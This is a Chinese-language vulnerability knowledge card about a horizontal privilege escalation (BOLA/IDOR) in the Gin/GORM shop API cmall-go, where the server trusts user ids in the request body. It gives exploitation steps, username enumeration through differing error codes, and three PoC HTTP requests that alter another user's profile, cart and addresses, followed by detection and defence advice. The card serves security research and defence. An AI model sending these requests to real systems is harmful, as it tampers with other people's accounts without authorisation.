---
id: web-generic-auth-gin-body-userid-bola-horizontal-idor
title: Gin/GORM API 信任请求体中的 user_id/id：登录用户水平越权修改他人资料、购物车与收货地址
type: scenario
domain: web
path: web/generic/auth
technique: gin-body-userid-bola-horizontal-idor
tags:
- web
- auth
- idor
- bola
- gin
- gorm
- jwt
- horizontal-privilege-escalation
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-10'
updated: '2026-12-10'
verification:
  verified_by: verifier-V1034
  verified_at: '2026-12-10T08:59:16+08:00'
  notes: 已对照原文与全部 30 张图片核对：cmall-go(Gin v1.5.0/gorm v1.9.10)，JWT 中间件仅认证，PUT /api/v1/user 按请求体 id=2 改资料、POST /api/v1/carts user_id=2 加购、POST /api/v1/addresses user_id=2 建地址，图31-35 复现一致；用户名枚举 10003/10004 与原文一致。卡内无 sources/URL/作者/文章ID，路径 web/generic/auth 合法；表内版本是项目依赖版本非受影响版本，未设 affected_versions。dedup 全为 new。未验证点：未实机复现。
url: /docs/web/generic/auth/web-generic-auth-gin-body-userid-bola-horizontal-idor/
draft: false
kb_aliases:
- cmall-go 水平越权
- Gin BOLA
- JWT 已认证但对象级授权缺失
- user_id 请求体篡改
- Go API 越权
---

## 一句话结论

Gin 应用只靠 JWT 中间件确认“已登录”，各 handler 却把请求体里的 `id`/`user_id` 直接当作操作对象：任何已登录用户都能以他人 id 调用 `PUT /api/v1/user` 改资料、`POST /api/v1/carts` 往他人购物车加商品、`POST /api/v1/addresses` 给他人创建收货地址——服务端从不比较该 id 与 JWT 会话中的当前用户，形成典型对象级授权缺失（BOLA/水平越权）。

## 原理

- **认证 ≠ 授权**：`authed.Use(middleware.JWT())` 只保证请求携带有效 token，handler 内 `c.ShouldBind(&service)` 绑定的是客户端 JSON，其中 `id`/`user_id` 完全由攻击者填写。
- **GORM 按传入主键查询并保存**：`model.DB.First(&user, service.ID)` 取任意用户记录后，把 `Nickname/UserName/Avatar` 覆盖为请求值再 `DB.Save`；购物车 `DB.Where("user_id=? AND product_id=?", service.UserID, ...)`、地址 `model.Address{UserID: service.UserID, ...}` + `DB.Create` 同样直接使用请求体里的 user_id。
- **会话主体未参与判断**：中间件解出的当前用户 ID（如 session 里的 `userId`）没有传入 service 与目标 id 做一致性校验，也没有从 token 派生 user_id，导致越权成立。
- **用户名枚举的伴随问题**：登录对“用户不存在”和“密码错误”返回不同 code/msg（如 10003 该用户不存在 vs 10004 账号密码错误），可先枚举用户名再结合越权/撞库利用。

## 触发条件

- API 使用 JWT/Session 完成认证，但业务 handler 接受请求体中的对象 id/user_id 作为操作目标。
- 服务端未校验该 id 是否等于当前会话用户，或未按会话主体派生查询条件。
- 攻击者拥有任意一个普通账号（注册或已有凭据）。
- 目标对象 id 可预测/可枚举（自增）或有其他泄露渠道。

## 利用步骤

1. 注册/登录普通用户 A，取得 JWT。用不同的错误回显确认用户名枚举（不存在 vs 密码错误）。
2. 修改资料：`PUT /api/v1/user`，Body `{"id":2,"nickname":"...","user_name":"...","avatar":"..."}`，用 A 的 token 提交，即可改写 id=2 用户的昵称/用户名；响应回显被改后的目标用户对象。
3. 购物车：`POST /api/v1/carts`，Body `{"user_id":2,"product_id":1}`，服务端按 user_id=2 查询/创建购物车记录，A 的账号可替 B 加购。
4. 收货地址：`POST /api/v1/addresses`，Body `{"user_id":2,"name":"aa","phone":"188...","address":"..."}`，直接为 B 创建收货地址；`GET /api/v1/addresses/:id` 等接口同样可按 id 读取。
5. 遍历 id 批量修改/读取，结合登录枚举扩大影响。

## PoC

```http
PUT /api/v1/user HTTP/1.1
Host: target
Authorization: Bearer <A 的 JWT>
Content-Type: application/json

{"id":2,"nickname":"zzzzzz","user_name":"zzzzzz","avatar":"as"}
```

```http
POST /api/v1/carts HTTP/1.1
Host: target
Authorization: Bearer <A 的 JWT>
Content-Type: application/json

{"user_id":2,"product_id":1}
```

```http
POST /api/v1/addresses HTTP/1.1
Host: target
Authorization: Bearer <A 的 JWT>
Content-Type: application/json

{"user_id":2,"name":"aa","phone":"188","address":"asdf"}
```

## 变体与关联

- 变体：目标对象 id 从 `id` 换成 `loginid`、`couponId`、`teamId` 等参数，本质同为 BOLA；关联 [[web-generic-auth-bathroom-booking-loginid-idor]]、[[web-generic-auth-coupon-id-parameter-tampering-idor]]。
- 变体：先按 id 未授权读取，再以读取到的 email/username 为键改密或覆盖会话，见 [[web-generic-auth-admintwo-email-idor-session-rebind-any-user-login]]。
- 用户名枚举：不同错误码/文案区分用户存在性，关联 [[web-generic-auth-error-message-username-enumeration]]。
- 边界：若服务端从 JWT 派生 user_id、或对对象做 owner 校验、或使用不可枚举 UUID 且无泄露，则越权不成立。

## 检测与防御

- 检测：同一 token 在短时间内对多个不同 user_id/id 的资源执行写操作；请求体 user_id 与会话主体不一致；自增 id 接口高频遍历。
- 防御：服务端从会话/JWT 派生当前用户，禁止请求体覆盖主体 id；对每个对象访问做 owner/租户校验（BOLA 防护）；使用非枚举 ID；登录错误信息统一化；对敏感接口做审计日志与频率限制。
